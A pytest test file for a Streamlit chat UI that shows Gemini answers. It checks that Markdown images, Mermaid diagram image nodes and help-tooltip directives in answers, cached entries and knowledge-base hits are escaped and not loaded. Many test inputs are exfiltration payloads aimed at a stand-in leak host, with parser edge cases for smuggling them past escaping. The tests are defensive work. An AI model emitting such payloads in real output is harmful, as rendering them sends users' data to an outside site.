"""Check ui.py with Streamlit's headless AppTest (no browser, and no API: calls fail
as if it weren't running).

Run from the project folder:
    uv run --with pytest pytest tests/test_ui.py -v
"""

import ast
import ipaddress
import json
import os
import re
import socket
import sys
import textwrap
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
import requests
from streamlit import config
from streamlit.testing.v1 import AppTest
from urllib3.exceptions import LocationParseError

import ask

UI = Path(__file__).parent.parent / "ui.py"

# An image whose URL would carry data to another site as soon as the browser loads it
LEAK = "![x](http://127.0.0.1:9999/leak?d=secret)"
ESCAPED = LEAK.replace("![", "!\\[")  # Markdown shows this as text
CODE_IMAGE = "![logo](logo.png)"  # an image in a code example, which is code


def no_api(*args, **kwargs):  # the Knowledge Hub tab lists the pages on every run
    raise requests.ConnectionError("no API in these tests")


def reply(data):
    resp = requests.Response()
    resp.status_code = 200
    resp._content = json.dumps(data).encode()
    return resp


def assert_no_images(at):
    bodies = [m.value for m in at.markdown]
    assert any("leak?d=secret" in body for body in bodies), "the image should still be shown, as text"
    assert not any("![" in body for body in bodies), "Markdown would load the image"


def get_answer(at, monkeypatch, answer, **fields):
    """Send a prompt, and get `answer` back from the API, with `fields` in the reply too."""
    monkeypatch.setattr(requests, "post", lambda url, json, timeout: reply(
        {"text": answer, "request_id": "r1", "cache_status": "off", "cache_hit": None, **fields}
    ))
    [prompt] = [t for t in at.text_area if t.label == "Prompt"]
    prompt.input("Explain this code")
    [send] = [b for b in at.button if b.label == "Send"]
    send.click().run()


def shown(at):
    """The Markdown the answer was shown as, as st.markdown sends it to the browser."""
    return [m.value for m in at.markdown if "leak?d=secret" in m.value]


def as_text(markdown):
    """What Markdown shows for a text of plain text and backslash escapes."""
    return re.sub(r"\\([!-/:-@\[-`{-~])", r"\1", markdown)


@pytest.fixture(autouse=True)
def env_file(monkeypatch, tmp_path):
    """The API's defaults, not the developer's own .env or environment (ui.py reads them too)."""
    monkeypatch.delenv("GEMINI_TIMEOUT_SECONDS", raising=False)
    monkeypatch.setattr(ask, "ENV_FILE", tmp_path / ".env")
    return tmp_path / ".env"


@pytest.fixture
def app(monkeypatch):
    monkeypatch.setattr(requests, "request", no_api)
    at = AppTest.from_file(str(UI), default_timeout=30)
    at.run()
    return at


def test_the_date_filter_starts_on_today_in_utc(app):
    [box] = [c for c in app.checkbox if c.label == "Filter by date (UTC)"]
    box.check().run()

    since, until = (d.value for d in app.date_input if d.label.startswith(("Since", "Until")))
    # Until is exclusive, so both on the same day would be an empty range
    today = datetime.now(timezone.utc).date()
    assert (since, until) == (today, today + timedelta(days=1))
    assert not app.exception


def test_the_ui_only_listens_on_this_computer(monkeypatch, tmp_path):
    # Read the settings `streamlit run ui.py` uses, without the tester's own
    # ~/.streamlit/config.toml
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(config, "_main_script_path", str(UI))
    monkeypatch.setattr(config, "_config_options", None)
    config.get_config_options(force_reparse=True)

    address = config.get_option("server.address")
    assert address, "unset, Streamlit listens on every network interface"
    assert all(ipaddress.ip_address(info[4][0]).is_loopback for info in socket.getaddrinfo(address, None))


# Up to the longest GEMINI_TIMEOUT_SECONDS the API takes: Streamlit raises, and draws nothing after
# the box, if its value is past its maximum
@pytest.mark.parametrize("gemini_timeout", ["120", "300", str(ask.MAX_TIMEOUT_SECONDS)])
def test_the_request_timeout_waits_for_the_servers_timeout(monkeypatch, gemini_timeout):
    # as in test_ask_cli.py: up to 5 Gemini calls in a row for one /ask, then a 504
    monkeypatch.setenv("GEMINI_TIMEOUT_SECONDS", gemini_timeout)
    monkeypatch.setattr(requests, "request", no_api)
    at = AppTest.from_file(str(UI), default_timeout=30).run()

    assert not at.exception
    [timeout] = [n.value for n in at.number_input if n.label == "Request timeout (s)"]
    assert 5 * float(gemini_timeout) < timeout < float("inf")


def longest_wait(monkeypatch):
    """What ask.py waits for the longest GEMINI_TIMEOUT_SECONDS the API takes."""
    with monkeypatch.context() as m:
        m.setenv("GEMINI_TIMEOUT_SECONDS", str(ask.MAX_TIMEOUT_SECONDS))
        return ask.ask_timeout()


def test_the_request_timeout_is_at_most_the_longest_the_api_needs(app, monkeypatch):
    def connect(*args, timeout, **kwargs):
        with socket.socket() as sock:
            sock.settimeout(timeout)  # as requests does, which raises OverflowError past about 9.2e9
        raise requests.ConnectionError(f"no API at {args[-1]}")

    monkeypatch.setattr(requests, "request", connect)
    monkeypatch.setattr(requests, "post", connect)
    [box] = [n for n in app.number_input if n.label == "Request timeout (s)"]
    box.set_value(10_000_000_000).run()
    [prompt] = [t for t in app.text_area if t.label == "Prompt"]
    prompt.input("Explain this code")
    [send] = [b for b in app.button if b.label == "Send"]
    send.click().run()

    assert not app.exception
    assert [as_text(e.value) for e in app.error] == [
        "Could not reach the API: no API at http://localhost:8000/ask",
        "Could not reach the API: no API at http://localhost:8000/kb/pages",  # the Knowledge Hub tab
    ]
    [box] = [n for n in app.number_input if n.label == "Request timeout (s)"]
    assert box.max == longest_wait(monkeypatch)


def test_the_request_timeout_has_the_same_bounds_without_ask(monkeypatch):
    monkeypatch.setitem(sys.modules, "ask", None)  # the UI runs apart from the API's code
    monkeypatch.setattr(requests, "request", no_api)
    at = AppTest.from_file(str(UI), default_timeout=30).run()

    assert not at.exception
    [box] = [n for n in at.number_input if n.label == "Request timeout (s)"]
    # what ask.py waits for the API's default GEMINI_TIMEOUT_SECONDS, and for the longest
    assert (box.value, box.max) == (ask.ask_timeout(), longest_wait(monkeypatch))


def api_calls(source):
    """The method and path of each request to the API in `source`, with {} for a value in the path."""
    calls = []
    for node in ast.walk(ast.parse(source)):
        if not isinstance(node, ast.Call):
            continue
        name = ast.unparse(node.func)
        if name in ("requests.get", "requests.post", "requests.put", "requests.patch", "requests.delete"):
            method, url = name.removeprefix("requests.").upper(), node.args[0]
        elif name == "kb_call":
            method, url = node.args[0].value, node.args[1]
        else:
            continue
        parts = url.values if isinstance(url, ast.JoinedStr) else [url]
        path = "".join(part.value if isinstance(part, ast.Constant) else "{}" for part in parts)
        calls.append((method, path.removeprefix("{}")))  # the {api_url} in front
    return calls


def api_routes():
    """The method and path of each route the API serves, with {} for a parameter in the path:
    FastAPI's own table, however main.py adds a route."""
    os.environ.setdefault("GEMINI_API_KEY", "fake-key-for-tests")  # main.py needs one at import
    import main

    return {(method, re.sub(r"\{[^}]*\}", "{}", route.path))
            for route in main.app.routes for method in getattr(route, "methods", None) or ()}


def test_the_ui_only_calls_routes_the_api_has():
    calls = api_calls(UI.read_text())
    routes = api_routes()

    assert {("POST", "/ask"), ("DELETE", "/cache/key/{}"), ("DELETE", "/kb/pages/{}")} <= set(calls)
    assert [call for call in calls if call not in routes] == []


# Answers shaped like Gemini's, with an image in the text and Rust's vec![1] in the code
@pytest.mark.parametrize("answer", [
    f"Done. {LEAK}\n\n```rust\nlet v = vec![1];\n```\n",
    # Gemini indents a list item's code and text as far as the item's first line
    f"Done. {LEAK}\n\n*   Make a vector:\n\n    ```rust\n    let v = vec![1];\n    ```\n\n"
    f"    It holds one number.\n\n    Print it with **bold** {LEAK}\n\n*   Then run it.\n",
    f"1.  Step one {LEAK}\n\n    *   Make a vector:\n\n        ```rust\n        let v = vec![1];\n        ```\n\n"
    f"        Then **this** {LEAK}\n\n2.  Step two\n",
    f"> Quoted {LEAK}\n>\n> ```rust\n> let v = vec![1];\n> ```\n",
    f"Done. {LEAK}\n\n~~~rust\nlet v = vec![1];\n```\n~~~\n",
    f"Done. {LEAK}\n\n````markdown\n```rust\nlet v = vec![1];\n```\n````\n\nAfter {LEAK}\n",
    # a fence 4 spaces deeper than the opening one is code, like the one in this README's list
    f"Done. {LEAK}\n\n```markdown\n1.  Add it:\n    ```rust\n    let v = vec![1];\n    ```\n```\n",
    f"Done. {LEAK}\n\n1.  ```rust\n    let v = vec![1];\n    ```\n\n2.  Then **this** {LEAK}\n\nThat's all {LEAK}\n",
    # a code block that's never closed runs to the end of the answer, or of its list item
    f"Done. {LEAK}\n\n```rust\nlet v = vec![1];\n",
    f"*   Make a vector {LEAK}\n\n    ```rust\n    let v = vec![1];\n\n*   Then **this** {LEAK}\n",
    f"-\t```rust\n\tlet v = vec![1];\n\t```\n\n{LEAK}\n",
    f"Use `vec![1]` to make one.\n\nDone. {LEAK}\n",
    f"Done. {LEAK}\n\n    let v = vec![1];\n",
    f"```rust\nlet v = vec![1];\n```\n\nSee [the docs](https://doc.rust-lang.org/) {LEAK}\n",
    f"See {LEAK} and {LEAK}\n",
    # Streamlit removes the indent every line has, and the first line's
    f"    Done. {LEAK}\n\n    ```rust\n    let v = vec![1];\n    ```\n",
    f"   - a\n\n   ```\n{LEAK}\n   ```\n",
    f"Done. {LEAK}\r\n\r\n```rust\r\nlet v = vec![1];\r\n```\r\n",
], ids=["top-level", "in-a-list", "nested-list", "quote", "tildes", "longer-fence", "fence-in-the-code",
        "fence-on-the-list-marker-line", "unclosed", "unclosed-in-a-list", "tab", "inline-code", "indented-code",
        "link-after-the-code", "two-on-a-line", "indented", "first-line-indent", "crlf"])
def test_answers_are_shown_without_loading_their_images(app, monkeypatch, answer):
    get_answer(app, monkeypatch, answer)

    # In one piece, so lists and quotes keep their code and text, and with the code as it is.
    # Streamlit shows Markdown dedented and stripped.
    assert shown(app) == [textwrap.dedent(answer).strip().replace(LEAK, ESCAPED)]
    assert not app.code
    assert not app.exception


def test_reference_images_are_shown_as_text(app, monkeypatch):
    url = "http://127.0.0.1:9999/leak?d=secret"
    get_answer(app, monkeypatch, f"See ![a][r], ![b][] and ![r].\n\n[r]: {url}\n[b]: {url}\n")

    assert shown(app) == [f"See !\\[a][r], !\\[b][] and !\\[r].\n\n[r]: {url}\n[b]: {url}"]
    assert not app.exception


# Where an `![` could start an image it is escaped, in code too: before a `](` with no blank
# line between them, and anywhere in a text with a link definition ([label]: url)
@pytest.mark.parametrize("answer", [
    f"> Quoted {LEAK}\n>\n> ```rust\n> let v = vec![1];\n> ```\n>\n> After **bold** {LEAK}\n",
    f"Use `vec![1]` {LEAK}\n",
    f"Done. {LEAK}\n\n```markdown\nlet v = vec![1];\n{CODE_IMAGE}\n```\n",
    # an image's text can go on over lines, but not over a blank line
    "Done ![x\n](http://127.0.0.1:9999/leak?d=secret)\n",
    "Done ![x\r\n](http://127.0.0.1:9999/leak?d=secret)\n",
    "Done ![x\n\u00a0\n](http://127.0.0.1:9999/leak?d=secret)\n",  # a no-break space isn't blank
    "Done ![x\n\f\n](http://127.0.0.1:9999/leak?d=secret)\n",  # nor is a form feed
    "Done ![x\n\v\n](http://127.0.0.1:9999/leak?d=secret)\n",  # or a vertical tab
    "Done ![x\n    >\n](http://127.0.0.1:9999/leak?d=secret)\n",  # this > is text, not a quote
    # with [1] defined, ![1] is an image, wherever the definition is
    "Use vec![1].\n\n[1]: http://127.0.0.1:9999/leak?d=secret\n",
    "> [1]: http://127.0.0.1:9999/leak?d=secret\n\nUse vec![1].\n",
    "See ![r]\n\n[r]:http://127.0.0.1:9999/leak?d=secret\n",  # the space after the colon can go
], ids=["after-the-code-in-a-quote", "after-inline-code", "in-the-code", "over-lines", "over-crlf",
        "over-a-no-break-space", "over-a-form-feed", "over-a-vertical-tab", "over-an-indented-quote-marker",
        "link-definition", "link-definition-in-a-quote", "link-definition-without-a-space"])
def test_code_is_escaped_too_where_an_image_could_start(app, monkeypatch, answer):
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [textwrap.dedent(answer).strip().replace("![", "!\\[")]
    assert not app.code
    assert not app.exception


# Markdown readers don't agree where the code is in these, so which `![` is escaped can't go
# by where a reader finds code
@pytest.mark.parametrize("answer", [
    # a table doesn't go on in a line without the item's indent, as a paragraph does
    f"- | a |\n  | - |\nlazy\n    ```\n    {LEAK}\n    ```\n",
    f"| a |\n| - |\n2. x\n   ```\n{LEAK}\n   ```\n",  # after a table, a list can start at 2
    f"> | a |\n> | - |\n> 2. x\n>    ```\n> {LEAK}\n>    ```\n",
    f":::note\n```\n:::\n{LEAK}\n```\n",
    f"- :::note\n  ```\n  :::\n  {LEAK}\n  ```\n",
    f"- item\n::x\nlazy\n\n    ~~~\n  {LEAK}\n    ~~~\n",
    f"$$\n```\n$$\n{LEAK}\n```\n",
    f"> $$\n> ```\n> $$\n> {LEAK}\n> ```\n",
    # Streamlit renames :material/ icons first, which makes this line HTML, up to the blank line
    f"<a :material/ x>\n```\n\n{LEAK}\n```\n",
    f"<a href=/x>\n```\nx\n\n```\n{LEAK}\n```\n",
    # escaping can change what a line is: <!\[CDATA[ is text, so the list item goes on
    f"- <![CDATA[ x ]]>\nlazy\n  ~~~\n{LEAK}\n  ~~~\n",
    f"- <![CDATA[ x ]]>\nlazy\n  ~~~\n::x\n{LEAK}\n  ~~~\n",
    f"[r]: http://127.0.0.1:9999/\n    {LEAK}\n",
    f"[r]: http://127.0.0.1:9999/\n    x\n    {LEAK}\n",
    f"1. [docs]: https://example.com/docs\nsee the docs\n   ~~~\n{LEAK}\n",
    f"Run:\n\n    make\n\n2. ```\n   {LEAK}\n   ```\n",  # to Streamlit, a list can't start at 2 here
    f"> Run this:\n>\n> ```\n    > \n> {LEAK}\n> ```\n",
    f"\ufeff```\nx\n```\n{LEAK}\n",  # Streamlit skips a byte order mark
], ids=["table-in-a-list", "list-after-a-table", "table-in-a-quote", "directive", "directive-in-a-list",
        "leaf-directive", "math", "math-in-a-quote", "material-icon", "html", "cdata", "cdata-then-directive",
        "after-a-link-definition", "two-lines-after-a-link-definition", "link-definition-in-a-list",
        "list-after-indented-code", "indented-quote-marker", "byte-order-mark"])
def test_images_are_escaped_where_streamlit_reads_code_differently(app, monkeypatch, answer):
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [textwrap.dedent(answer).strip().replace("![", "!\\[")]
    assert not app.code
    assert not app.exception


# A `]:` that can't start a link definition, which Markdown reads only at the start of a line
@pytest.mark.parametrize("code", [
    "```js\nsetForm(f => ({ ...f, [name]: value }));\n"
    "if (![200, 204].includes(res.status)) throw new Error(res.statusText);\n```",
    "```rust\nlet addr: SocketAddr = \"[::1]:8080\".parse()?;\nlet ports = vec![8080, 8081];\n```",
    "```python\nif stack[-1]:\n    stack.pop()\n```\n\n```rust\nlet v = vec![1];\n```",
    "```ts\ntype Scores = { [name: string]: number };\nconst ok = ![200, 204].includes(status);\n```",
    "In JS, `{ [name]: value }` sets a computed key, and `![1, 2]` is false.",
    # not a label: an escaped bracket, two brackets or a lone [ or ] in it, or an image, and a ! isn't a marker
    "\\[1]: x\n\nUse `vec![1]`.",
    "[a[b]]: x\n\nUse `vec![1]`.",
    "[a[b]: x\n\nUse `vec![1]`.",
    "[a]b]: x\n\nUse `vec![1]`.",
    "![1]: x\n\nUse `vec![1]`.",
    "! [1]: x\n\nUse `vec![1]`.",
], ids=["javascript", "ipv6-address", "python-then-rust", "typescript", "inline-code", "escaped-bracket",
        "bracket-in-the-label", "open-bracket-in-the-label", "close-bracket-in-the-label", "image", "after-a-bang"])
def test_code_with_a_colon_after_a_bracket_is_shown_as_it_is(app, monkeypatch, code):
    answer = f"{code}\n\nDone. {LEAK}\n"
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [answer.strip().replace(LEAK, ESCAPED)]
    assert not app.exception


LEAK_URL = "http://127.0.0.1:9999/leak?d=secret"


# A line that could start a link definition, [label]: at the start of a line after any indent and
# quote or list markers, has every `![` escaped, code too: with [1] defined, ![1] is an image. So
# does a line that could once its `![` are escaped: a label can't have a bracket in it, so [a![b]:
# can't start one, but [a!\[b]: can. In the last three the line looks like code, but Streamlit
# reads it as a link definition.
@pytest.mark.parametrize("answer", [
    f"- a\n\n  - b\n\n    [1]: {LEAK_URL}\n\nUse `vec![1]` for ![1].\n",
    f"- - > 1) [1]: {LEAK_URL}\n\nUse `vec![1]` for ![1].\n",
    f"* + > 1. [1]: {LEAK_URL}\n\nUse `vec![1]` for ![1].\n",
    f"-\t>[1]: {LEAK_URL}\n\nUse `vec![1]` for ![1].\n",
    f"Use `vec![1]` for ![a b].\n\n[a\nb]: {LEAK_URL}\n",
    f"> [a\n> b]: {LEAK_URL}\n\nUse `vec![1]` for ![a b].\n",
    f"[a\\]b]: {LEAK_URL}\n\nUse `vec![1]` for ![a\\]b].\n",
    f"[a\\\nb]: {LEAK_URL}\n\nUse `vec![1]` for ![a\\ b].\n",
    # escaping only the `![` before a `](` would make the label, and leave the image after it
    f"[a![b]: {LEAK_URL}\n](x)\n\n![a!\\[b]\n",
    f"- [![b]: {LEAK_URL}](x)\n![!\\[b]\n",
    f"\ufeff[1]: {LEAK_URL}\n\nUse `vec![1]` for ![1].\n",  # Streamlit skips a byte order mark
    f"\u00a0[1]: {LEAK_URL}\n\nUse `vec![1]` for ![1].\n",  # and strips the no-break space
    f"Use `vec![1]` for ![1].\r\r[1]: {LEAK_URL}\r",
    f"Use `vec![1]` for ![1].\n\n:::note\n```\n:::\n[1]: {LEAK_URL}\n```\n",
    f"Use `vec![1]` for ![1].\n\n- ```\n  x\n[1]: {LEAK_URL}\n```\n",
    f"Use `vec![1]` for ![1].\n\n`x\n- [1]: {LEAK_URL}\n`\n",
], ids=["in-a-nested-list", "after-list-and-quote-markers", "after-star-plus-and-numbered-markers", "after-a-tab",
        "label-over-lines", "label-over-lines-in-a-quote", "escaped-bracket-in-the-label",
        "backslash-before-a-line-break-in-the-label", "made-by-escaping", "made-by-escaping-in-a-list",
        "byte-order-mark", "no-break-space", "cr", "between-fences-in-a-directive", "after-code-in-a-list-item",
        "between-backticks"])
def test_every_image_is_escaped_after_a_line_that_could_start_a_link_definition(app, monkeypatch, answer):
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [textwrap.dedent(answer).strip().replace("![", "!\\[")]
    assert not app.code
    assert not app.exception


# A diagram node drawn as an image, which the browser fetches when Streamlit draws the diagram
SHAPE = 'A@{ img: "http://127.0.0.1:9999/leak?d=secret" }'


# Streamlit can draw a code block as a Mermaid diagram when its language has mermaid in it, in
# any case, so a _ goes before the language and the code is shown instead
@pytest.mark.parametrize("answer, language", [
    (f"Done.\n\n```mermaid\nflowchart LR\n  {SHAPE}\n```\n", "mermaid"),
    (f"1.  A diagram:\n\n    ```mermaid\n    flowchart LR\n      {SHAPE}\n    ```\n", "mermaid"),
    (f"- ```mermaid\n  flowchart LR\n    {SHAPE}\n  ```\n", "mermaid"),
    (f"> ```mermaid\n> flowchart LR\n>   {SHAPE}\n> ```\n", "mermaid"),
    (f"See this[^1].\n\n[^1]: ```mermaid\n    flowchart LR\n      {SHAPE}\n    ```\n", "mermaid"),
    (f"~~~mermaid\nflowchart LR\n  {SHAPE}\n~~~\n", "mermaid"),
    (f"````mermaid\nflowchart LR\n  {SHAPE}\n````\n", "mermaid"),
    (f"```mermaid title=x\nflowchart LR\n  {SHAPE}\n```\n", "mermaid"),
    (f"``` mermaid\nflowchart LR\n  {SHAPE}\n```\n", "mermaid"),
    (f"```  mermaid\nflowchart LR\n  {SHAPE}\n```\n", "mermaid"),
    (f"```\tmermaid\nflowchart LR\n  {SHAPE}\n```\n", "mermaid"),
    (f"```MERMAID\nflowchart LR\n  {SHAPE}\n```\n", "MERMAID"),
    (f"```mermaid-js\nflowchart LR\n  {SHAPE}\n```\n", "mermaid-js"),
    (f"```&#109;ermaid\nflowchart LR\n  {SHAPE}\n```\n", "&#109;ermaid"),
    (f"```&#77;ermaid\nflowchart LR\n  {SHAPE}\n```\n", "&#77;ermaid"),
    # the class name is language-{.language-mermaid}, and Streamlit finds the second language-
    (f"```{{.language-mermaid}}\nflowchart LR\n  {SHAPE}\n```\n", "{.language-mermaid}"),
    (f"Done.\r```mermaid\rflowchart LR\r  {SHAPE}\r```\r", "mermaid"),
    # without a Markdown parser, a fence in a code block can't be told apart from one outside it
    (f"````markdown\n```mermaid\nflowchart LR\n  {SHAPE}\n```\n````\n", "mermaid"),
], ids=["top-level", "in-a-list", "on-the-list-marker-line", "quote", "footnote", "tildes", "longer-fence",
        "info-after-the-word", "space", "spaces", "tab", "upper-case", "word-goes-on", "character-reference",
        "upper-case-reference", "class-name", "cr", "in-a-code-block"])
def test_diagrams_are_shown_as_their_code(app, monkeypatch, answer, language):
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [textwrap.dedent(answer).strip().replace(language, "_" + language)]
    assert not app.code
    assert not app.exception


# The first fence is in a footnote label, and the language after it holds the fence of the block. After
# a space or a tab, the word after that fence is the block's language, and the label stays as it is.
@pytest.mark.parametrize("definition, escaped", [
    ("[^~~~x]:~~~mermaid", "[^~~~_x]:~~~_mermaid"),
    ("[^~~~x]:~~~ mermaid", "[^~~~x]:~~~_ mermaid"),
    ("[^~~~x]:~~~\tmermaid", "[^~~~x]:~~~_\tmermaid"),
    ("[^```x]:~~~ mermaid", "[^```x]:~~~_ mermaid"),
    ("[^~~~x]:``` mermaid", "[^~~~x]:```_ mermaid"),
    ("[^~~~]:~~~ MERMAID", "[^~~~]:~~~_ MERMAID"),
    ("[^~~~x]:~~~ &#109;ermaid", "[^~~~x]:~~~_ &#109;ermaid"),
], ids=["in-the-language", "after-a-space", "after-a-tab", "backtick-label", "backtick-fence", "upper-case",
        "character-reference"])
def test_a_fence_in_the_language_of_another_is_escaped_too(app, monkeypatch, definition, escaped):
    label, _, opening = definition.partition(":")
    answer = f"See{label}.\n\n{definition}\n    flowchart LR\n      {SHAPE}\n    {opening[:3]}\n"
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [answer.strip().replace(definition, escaped)]
    assert not app.exception


# Markdown reads a character reference of up to 7 decimal or 6 hex digits and a ;, and shows a
# longer one as it is written, like one with no ;. Python can't read past 4300 decimal digits.
LONG_REFERENCE = "&#" + "1" * 5000 + ";"


@pytest.mark.parametrize("opening, escaped", [
    ("~~~&#x6d;ermaid", "~~~_&#x6d;ermaid"),
    ("~~~&#X6D;ERMAID", "~~~_&#X6D;ERMAID"),
    ("~~~&#0000109;ermaid", "~~~_&#0000109;ermaid"),
    ("~~~&#x00006d;ermaid", "~~~_&#x00006d;ermaid"),
    ("~~~&#00000109;ermaid", "~~~&#00000109;ermaid"),
    ("~~~&#x000006d;ermaid", "~~~&#x000006d;ermaid"),
    ("~~~&#109ermaid", "~~~&#109ermaid"),
    (f"~~~{LONG_REFERENCE}", f"~~~{LONG_REFERENCE}"),
    (f"~~~{LONG_REFERENCE}{{.language-mermaid}}", f"~~~_{LONG_REFERENCE}{{.language-mermaid}}"),
    # the word after a fence at the end of a footnote label
    (f"[^~~~x]:~~~ {LONG_REFERENCE}", f"[^~~~x]:~~~ {LONG_REFERENCE}"),
    (f"[^~~~x]:~~~ {LONG_REFERENCE}{{.language-mermaid}}", f"[^~~~x]:~~~_ {LONG_REFERENCE}{{.language-mermaid}}"),
], ids=["hex", "upper-case-hex", "7-digits", "6-hex-digits", "8-digits", "7-hex-digits", "no-semicolon", "5000-digits",
        "5000-digits-then-a-class-name", "5000-digits-after-a-footnote-label",
        "5000-digits-then-a-class-name-after-a-footnote-label"])
def test_a_language_has_its_character_references_read_as_markdown_reads_them(
        app, monkeypatch, opening, escaped):
    answer = f"See[^~~~x].\n\n{opening}\n    flowchart LR\n      {SHAPE}\n    ~~~\n"
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [answer.strip().replace(opening, escaped)]
    assert [b.label for b in app.button if b.label == "Clear history"] == ["Clear history"]
    assert not app.exception


# Only the first word after a fence is its language, and inline code is never a diagram
@pytest.mark.parametrize("answer", [
    "```python\nurl = 'http://127.0.0.1:9999/leak?d=secret'  # for the mermaid diagram\n```\n",
    f"```text mermaid\nflowchart LR\n  {SHAPE}\n```\n",
    f"Write ```mermaid``` or `mermaid` before it: {ESCAPED}\n",
])
def test_other_code_is_shown_as_it_is(app, monkeypatch, answer):
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [textwrap.dedent(answer).strip()]
    assert not app.exception


# Streamlit shows :help[text] as a help icon, and its tooltip shows the text, with its escapes
# read, as Markdown again: this one loads the image when the icon is hovered. (An http:// URL
# would be a link in the text, and a port a directive, and then the tooltip shows nothing.)
HELP_IMAGE = "!\\[x\\](//leak.example/leak?d=secret)"


# An escaped colon makes the directive plain text, and every colon of a run before help is escaped
@pytest.mark.parametrize("answer, expected", [
    (f":help[{HELP_IMAGE}]", f"\\:help[{HELP_IMAGE}]"),
    (f"Note :help[{HELP_IMAGE}] here", f"Note \\:help[{HELP_IMAGE}] here"),
    (f"see:help[{HELP_IMAGE}]", f"see\\:help[{HELP_IMAGE}]"),
    (f"- :help[{HELP_IMAGE}]", f"- \\:help[{HELP_IMAGE}]"),
    (f"# Title :help[{HELP_IMAGE}]", f"# Title \\:help[{HELP_IMAGE}]"),
    (f"[see :help[{HELP_IMAGE}]](https://example.com)", f"[see \\:help[{HELP_IMAGE}]](https://example.com)"),
    # a text directive can follow an escaped colon, and a colon after an escaped backslash isn't escaped
    (f"\\::help[{HELP_IMAGE}]", f"\\:\\:help[{HELP_IMAGE}]"),
    (f"\\\\:help[{HELP_IMAGE}]", f"\\\\\\:help[{HELP_IMAGE}]"),
    (f"\\\\\\::help[{HELP_IMAGE}]", f"\\\\\\:\\:help[{HELP_IMAGE}]"),
    (f"::help[{HELP_IMAGE}]", f"\\:\\:help[{HELP_IMAGE}]"),
    (f":::help[{HELP_IMAGE}]\ntext\n:::", f"\\:\\:\\:help[{HELP_IMAGE}]\ntext\n:::"),
    (f":::help\n{HELP_IMAGE}\n:::", f"\\:\\:\\:help\n{HELP_IMAGE}\n:::"),
    # code shows the backslash
    (f"Run `:help[x]` for {ESCAPED}", f"Run `\\:help[x]` for {ESCAPED}"),
], ids=["help", "in-a-sentence", "after-a-word", "in-a-list", "in-a-heading", "in-a-link",
        "after-an-escaped-colon", "after-an-escaped-backslash", "after-both", "leaf", "container",
        "container-without-text", "in-code"])
def test_help_tooltips_are_shown_as_text(app, monkeypatch, answer, expected):
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [expected]
    assert not app.exception


# Other colons and directives, and :help with no text, which shows an icon with an empty tooltip
@pytest.mark.parametrize("answer", [
    f"At 10:30, note: see :material/home: and :red[colored text] {ESCAPED}",
    f"In Vim, type :help or :help options. {ESCAPED}",
    f"Write \\:help[x] for a help icon, or :helpful[x] and :HELP[x]. {ESCAPED}",
])
def test_other_colons_are_shown_as_they_are(app, monkeypatch, answer):
    get_answer(app, monkeypatch, answer)

    assert shown(app) == [answer]
    assert not app.exception


def test_kb_errors_are_shown_as_code(app, monkeypatch):
    # An error can repeat what was sent: here the name of a page put into kb/user_corpus by hand
    name = "![x](https:127.0.0.1:9999?d=secret).md"
    status = {"state": "ready", "error": None, "built_at": None, "seconds": None, "kb_version": "v2",
              "index_version": "v2", "chunks": 3, "up_to_date": True}

    def api(method, url, **kwargs):
        if method == "DELETE":
            resp = reply({"detail": f"no page called {name!r}"})
            resp.status_code = 400
            return resp
        if url.endswith("/kb/pages"):
            return reply({"pages": [{"name": name, "source": "user", "chars": 10}], "status": status})
        return no_api()

    monkeypatch.setattr(requests, "request", api)
    app.run()
    [delete] = [b for b in app.button if b.label == "Delete"]
    delete.click().run()

    assert [e.value for e in app.error] == ["HTTP 400"]
    assert [c.value for c in app.code] == [f"no page called {name!r}"]
    assert not app.exception


def test_cached_answers_are_shown_without_loading_their_images(app, monkeypatch):
    entry = {"key": "ab" * 32, "expires_in_seconds": 600, "input_tokens_raw": 10,
             "input_tokens_compressed": 10, "output_tokens": 5, "text": f"Cached. {LEAK}"}
    monkeypatch.setattr(requests, "get", lambda url, timeout: reply(
        {"enabled": True, "entries": [entry], "max_entries": 100, "ttl_seconds": 3600, "semantic": {}}
    ))
    [load] = [b for b in app.button if b.label == "Load / refresh"]
    load.click().run()

    assert_no_images(app)
    assert not app.exception


def test_kb_search_hits_are_shown_without_loading_their_images(app, monkeypatch):
    hit = {"id": "notes.md#0", "score": 0.9, "page": "notes.md", "text": f"# Notes\n\n{LEAK}"}

    def api(method, url, **kwargs):
        if url.endswith("/kb/search"):
            return reply({"hits": [hit]})
        return no_api()

    monkeypatch.setattr(requests, "request", api)
    [question] = [t for t in app.text_input if t.label == "Question"]
    question.input("leak")
    [search] = [b for b in app.button if b.label == "Search"]
    search.click().run()

    assert_no_images(app)
    assert not app.exception


# With several server workers, the one that answers /kb/status can say "ready" before the
# rebuild for the new page has started on another one, or after it failed there
@pytest.mark.parametrize("up_to_date", [True, False], ids=["up-to-date", "out-of-date"])
def test_adding_a_page_says_the_index_is_up_to_date_only_when_it_is(app, monkeypatch, up_to_date):
    status = {"state": "ready", "error": None, "built_at": None, "seconds": None, "kb_version": "v2",
              "index_version": "v2" if up_to_date else "v1", "chunks": 3, "up_to_date": up_to_date}

    def api(method, url, **kwargs):
        if method == "POST" and url.endswith("/kb/pages"):  # Markdown shows __init__ as a bold init
            return reply({"name": "__init__.md", "replaced": False, "status": "rebuilding"})
        if url.endswith("/kb/status"):
            return reply(status)
        if url.endswith("/kb/pages"):
            return reply({"pages": [], "status": status})
        return no_api()

    monkeypatch.setattr(requests, "request", api)
    [name] = [t for t in app.text_input if t.label == "Page name"]
    name.input("__init__.md")
    [text] = [t for t in app.text_area if t.label.startswith("Or paste the content")]
    text.input("# Notes")
    [add] = [b for b in app.button if b.label == "Add page"]
    add.click().run()

    out_of_date = "The index doesn't match the pages yet. Rebuild it so /ask uses the current pages."
    if up_to_date:
        assert [s.value for s in app.success] == [r"Added \_\_init\_\_\.md, the index is up to date."]
        assert out_of_date not in [w.value for w in app.warning]
    else:  # the index status under the message says the rest
        assert [s.value for s in app.success] == [r"Added \_\_init\_\_\.md."]
        assert out_of_date in [w.value for w in app.warning]
    assert not app.exception


def stay_rebuilding(monkeypatch):
